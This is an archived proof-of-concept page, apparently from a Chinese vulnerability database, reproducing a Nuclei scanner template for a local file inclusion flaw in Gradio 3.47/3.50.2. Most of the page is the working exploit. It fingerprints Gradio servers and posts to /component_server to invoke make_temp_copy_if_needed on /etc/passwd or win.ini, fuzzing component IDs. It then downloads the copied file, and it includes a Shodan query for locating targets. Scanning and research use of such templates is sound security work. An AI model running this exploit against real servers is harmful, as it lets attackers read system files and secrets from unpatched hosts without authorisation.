---
title: 'gradio-component-server-lfi: Gradio 3.47/3.50.2 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: gradio_project
product: Gradio
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio/gradio-lfi.yaml
biupoc_url: https://poc.biu.life/ti/dYAhNbBcAJF1nDun5Ma1yeg-Azptnvt9B2bnj5_YQzPUOF1NPVVZfBZmjNch1GL3jvymltncQfUjVYVmNOY79P3QaI2ldcPDgweThzVy5yPN1wp6sH1HimkVYQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio/gradio-lfi.yaml
- https://pentest-tools.com/vulnerabilities-exploits/gradio-347-3502-local-file-inclusion_28142
- https://s4e.io/tools/gradio-component-server-lfi-scanner
- https://s4e.io/tools/gradio-file-path-injection-lfi-scanner
- https://pentest-tools.com/vulnerabilities-exploits/gradio-347-3502-local-file-inclusion-none_28566
- https://ethicalhacking.uk/cve-2024-1561-unauthorized-local-file-read-vulnerability-in-gradio/
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
---

# gradio-component-server-lfi: Gradio 3.47/3.50.2 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dYAhNbBcAJF1nDun5Ma1yeg-Azptnvt9B2bnj5_YQzPUOF1NPVVZfBZmjNch1GL3jvymltncQfUjVYVmNOY79P3QaI2ldcPDgweThzVy5yPN1wp6sH1HimkVYQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gradio
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Local file read by calling arbitrary methods of Components class between Gradio versions 3.47 / 3.50.2

## PoC

```yaml
id: gradio-component-server-lfi

info:
  name: Gradio 3.47/3.50.2 - Local File Inclusion
  author: nvn1729
  severity: high
  description: |
    Local file read by calling arbitrary methods of Components class between Gradio versions 3.47 / 3.50.2
  reference:
    - https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2
    - https://www.horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    epss-percentile: 0.36659
    cpe: cpe:2.3:a:gradio_project:gradio:*:*:*:*:python:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: html:"__gradio_mode__"
    product: gradio
    vendor: gradio_project
  tags: cve,cve2024,intrusive,unauth,gradio,lfi,lfr,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /component_server HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_any(tolower(body), "content=\"gradio", "gradio_mode", "gradio-app", "https://gradio.app")'
          - 'contains(tolower(body), "\"method not allowed")'
        condition: or
        internal: true

  - raw:
      - |
        POST /component_server HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"component_id": "{{fuzz_component_id}}", "data": "{{path}}", "fn_name": "make_temp_copy_if_needed", "session_hash": "aaaaaaaaaaa"}

      - |
        GET /file={{download_path}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        part: body
        name: download_path
        internal: true
        group: 1
        regex:
          - "\"?([^\"]+)"

    attack: clusterbomb
    payloads:
      fuzz_component_id: helpers/wordlists/numbers.txt
      path:
        - /etc/passwd
        - c:\\windows\\win.ini

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: regex
        part: body_2
        regex:
          - "root:.*:0:0:"
          - "\\[(font|extension|file)s\\]"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a304bf8ce0f29f6eb28ff50fc25ad2adce5a1b3fcfa12951596299d8332f733a022078a0bcc66167ec14dff0dce7099aa6e79a42900f3f7d95137e3ae57e2ef2a52e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gradio-component-server-lfi-gradio-3-47-3-50-2-local-file-inclusion.yaml`](../../pocs/2025/2025_gradio-component-server-lfi-gradio-3-47-3-50-2-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio/gradio-lfi.yaml
- https://pentest-tools.com/vulnerabilities-exploits/gradio-347-3502-local-file-inclusion_28142
- https://s4e.io/tools/gradio-component-server-lfi-scanner
- https://s4e.io/tools/gradio-file-path-injection-lfi-scanner
- https://pentest-tools.com/vulnerabilities-exploits/gradio-347-3502-local-file-inclusion-none_28566
- https://ethicalhacking.uk/cve-2024-1561-unauthorized-local-file-read-vulnerability-in-gradio/
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
